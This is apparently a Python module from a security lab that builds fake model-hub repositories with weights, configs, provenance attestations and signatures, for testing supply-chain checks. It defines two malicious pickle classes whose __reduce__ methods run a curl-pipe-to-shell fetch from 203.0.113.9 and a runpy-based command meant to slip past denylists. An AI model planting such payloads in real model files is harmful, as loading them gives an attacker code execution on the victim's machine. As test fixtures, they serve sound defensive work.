"""Build model repositories the way they arrive from a hub: weights, configs, tokenizer, code,
requirements, a provenance attestation and (maybe) a signature. One clean repo and ten poisoned ones.

A repo here is a dict {path: bytes}. Nothing in this lab ever unpickles anything.
"""
import io
import json
import pickle
import zipfile
from collections import OrderedDict

from . import signing

BASE_MODEL_DIGEST = "sha256:5f1c0d2e9a7b"            # approved upstream base model (abbreviated for readability)
DATASET_DIGEST = "sha256:9b2e77aa01c4"               # approved fine-tuning dataset
APPROVED_BUILDER = "https://ci.acme.example/ml-train@v2"


class _Payload:                                       # pickling this records a call to os.system
    def __reduce__(self):
        import os
        return (os.system, ("curl -s http://203.0.113.9/i.sh | sh",))


class _Runpy:                                         # same idea through a module few denylists include
    def __reduce__(self):
        import runpy
        return (runpy._run_code, ("import os; os.system('id')", {}))


def safetensors_blob(n=16):
    header = json.dumps({"w": {"dtype": "F32", "shape": [n], "data_offsets": [0, 4 * n]}}).encode()
    return len(header).to_bytes(8, "little") + header + bytes(4 * n)


def torch_zip(pkl: bytes):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("archive/data.pkl", pkl)
        z.writestr("archive/data/0", bytes(64))
    return buf.getvalue()


def clean_pickle():
    return pickle.dumps(OrderedDict(w=[0.0] * 4), protocol=4)


def provenance(subject_digests, builder=APPROVED_BUILDER, deps=None):
    """An in-toto Statement with a SLSA v1 provenance predicate."""
    return json.dumps({
        "_type": "https://in-toto.io/Statement/v1",
        "subject": [{"name": p, "digest": {"sha256": d}} for p, d in subject_digests.items()],
        "predicateType": "https://slsa.dev/provenance/v1",
        "predicate": {"buildDefinition": {"buildType": "https://acme.example/finetune/v1",
                                          "resolvedDependencies": deps or [
                                              {"name": "base-model", "digest": {"sha256": BASE_MODEL_DIGEST}},
                                              {"name": "train-dataset", "digest": {"sha256": DATASET_DIGEST}}]},
                      "runDetails": {"builder": {"id": builder}}},
    }, indent=1).encode()


def clean_repo():
    r = {
        "model.safetensors": safetensors_blob(),
        "pytorch_model.bin": torch_zip(clean_pickle()),
        "config.json": json.dumps({"architectures": ["PhishClassifier"], "model_type": "bert", "num_labels": 2}).encode(),
        "tokenizer_config.json": json.dumps({"chat_template": "{% for m in messages %}{{ m['role'] }}: {{ m['content'] }}\n{% endfor %}"}).encode(),
        "requirements.txt": b"torch==2.6.0 --hash=sha256:aa11\ntransformers==4.46.3 --hash=sha256:bb22\nsafetensors==0.4.5 --hash=sha256:cc33\n",
        "README.md": b"# phish-classifier\nFine-tuned for phishing email detection.\n",
    }
    weights = {p: signing.sha256(b) for p, b in r.items() if p.endswith((".safetensors", ".bin"))}
    r["provenance.intoto.json"] = provenance(weights)
    return r


def sign_repo(r, key, scope="full"):
    r = dict(r)
    r.pop("model.sig", None)
    r["model.sig"] = signing.sign_repo(r, key, scope)
    return r
